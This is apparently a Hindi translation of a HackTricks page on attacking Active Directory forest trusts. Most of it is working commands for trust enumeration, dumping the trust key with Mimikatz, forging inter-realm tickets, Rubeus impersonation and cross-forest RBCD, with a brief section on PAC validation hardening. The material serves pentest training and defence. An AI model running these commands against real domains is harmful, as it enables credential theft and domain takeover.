# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>बाहरी फ़ॉरेस्ट डोमेन - एकतरफ़ा (इनबाउंड) या द्विदिश

{{#include ../../banners/hacktricks-training.md}}

इस परिदृश्य में कोई बाहरी डोमेन आप पर भरोसा करता है (या दोनों एक-दूसरे पर भरोसा करते हैं), इसलिए आप उस डोमेन तक किसी तरह की पहुँच प्राप्त कर सकते हैं।

## <span class="translation-source-anchor" id="enumeration"></span>गणना

सबसे पहले, आपको **गणना** करके **ट्रस्ट** का पता लगाना होगा:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` से आप जल्दी देख सकते हैं कि अतिरिक्त पूर्वापेक्षाओं के बिना क्रॉस-फ़ॉरेस्ट दुरुपयोग के रास्ते (RBCD, SIDHistory) काम करने की संभावना है या नहीं।<sup>[[2]](#references)</sup>

पिछली गणना में पता चला कि उपयोगकर्ता **`crossuser`** , **`External Admins`** समूह में है, जिसके पास **बाहरी डोमेन के DC** में **एडमिन पहुँच** है।

## <span class="translation-source-anchor" id="initial-access"></span>प्रारंभिक पहुँच

अगर आपको दूसरे डोमेन में अपने उपयोगकर्ता की कोई **विशेष** पहुँच **नहीं मिली** , तो भी आप AD कार्यप्रणाली पर लौटकर **गैर-विशेषाधिकार प्राप्त उपयोगकर्ता से विशेषाधिकार बढ़ाने** की कोशिश कर सकते हैं (उदाहरण के लिए, kerberoasting जैसी तकनीकें):

आप **Powerview फ़ंक्शन** का उपयोग करके `-Domain` पैरामीटर के साथ **दूसरे डोमेन** की **गणना** कर सकते हैं, जैसे:

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>प्रतिरूपण

### <span class="translation-source-anchor" id="logging-in"></span>लॉग इन करना

बाहरी डोमेन तक पहुँच रखने वाले उपयोगकर्ताओं के क्रेडेंशियल के साथ किसी सामान्य तरीके का उपयोग करके आपको पहुँच मिल जानी चाहिए:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>SID इतिहास का दुरुपयोग

आप फ़ॉरेस्ट ट्रस्ट के पार [**SID इतिहास**](sid-history-injection.md) का भी दुरुपयोग कर सकते हैं।

यदि किसी उपयोगकर्ता को **एक फ़ॉरेस्ट से दूसरे फ़ॉरेस्ट में** माइग्रेट किया जाता है और **SID फ़िल्टरिंग सक्षम नहीं है**, तो **दूसरे फ़ॉरेस्ट से SID जोड़ना** संभव हो जाता है, और ट्रस्ट के **पार** प्रमाणीकरण करते समय यह **SID** , **उपयोगकर्ता के टोकन** में **जोड़ दिया जाएगा**।

> [!WARNING]
> याद दिला दें, आप साइनिंग कुंजी यहाँ से प्राप्त कर सकते हैं
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

आप वर्तमान डोमेन के उपयोगकर्ता का प्रतिरूपण करने वाला **TGT** , **विश्वसनीय** कुंजी से **साइन कर** सकते हैं।

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>उपयोगकर्ता का प्रतिरूपण करने की पूरी विधि

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>क्रॉस-फ़ॉरेस्ट RBCD, जब आप भरोसा करने वाले फ़ॉरेस्ट में किसी मशीन खाते को नियंत्रित करते हों (SID फ़िल्टरिंग / चयनात्मक प्रमाणीकरण नहीं)

यदि आपका विदेशी प्रिंसिपल (FSP) आपको ऐसे समूह में रखता है जो भरोसा करने वाले फ़ॉरेस्ट में कंप्यूटर ऑब्जेक्ट लिख सकता है (जैसे, `Account Operators` या कोई कस्टम प्रोविज़निंग समूह), तो आप उस फ़ॉरेस्ट के किसी लक्ष्य होस्ट पर **संसाधन-आधारित सीमित प्रतिनिधिमंडल** कॉन्फ़िगर करके वहाँ किसी भी उपयोगकर्ता का प्रतिरूपण कर सकते हैं:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

यह केवल तभी काम करता है जब **SelectiveAuthentication अक्षम** हो और **SID फ़िल्टरिंग** आपके नियंत्रण वाले SID को न हटाए। यह एक तेज़ पार्श्व-गमन का रास्ता है, जो SIDHistory गढ़ने से बचाता है और ट्रस्ट की समीक्षाओं में अक्सर छूट जाता है।<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>PAC सत्यापन को सुदृढ़ करना

**CVE-2024-26248**/**CVE-2024-29056** के लिए PAC हस्ताक्षर सत्यापन अपडेट, अंतर-फ़ॉरेस्ट टिकटों पर हस्ताक्षर लागू करते हैं। **संगतता मोड** में, गढ़े गए अंतर-क्षेत्र PAC/SIDHistory/S4U पथ अब भी बिना पैच वाले DC पर काम कर सकते हैं। **प्रवर्तन मोड** में, फ़ॉरेस्ट ट्रस्ट से होकर जाने वाला अहस्ताक्षरित या छेड़छाड़ किया गया PAC डेटा अस्वीकार कर दिया जाता है, जब तक कि आपके पास लक्ष्य फ़ॉरेस्ट ट्रस्ट कुंजी भी न हो। रजिस्ट्री ओवरराइड (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) उपलब्ध रहने तक इसे कमज़ोर कर सकते हैं।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Microsoft KB5037754 – CVE-2024-26248 और CVE-2024-29056 के लिए PAC सत्यापन में बदलाव](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [MS-PAC विनिर्देश – SID फ़िल्टरिंग और क्लेम रूपांतरण का विवरण](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
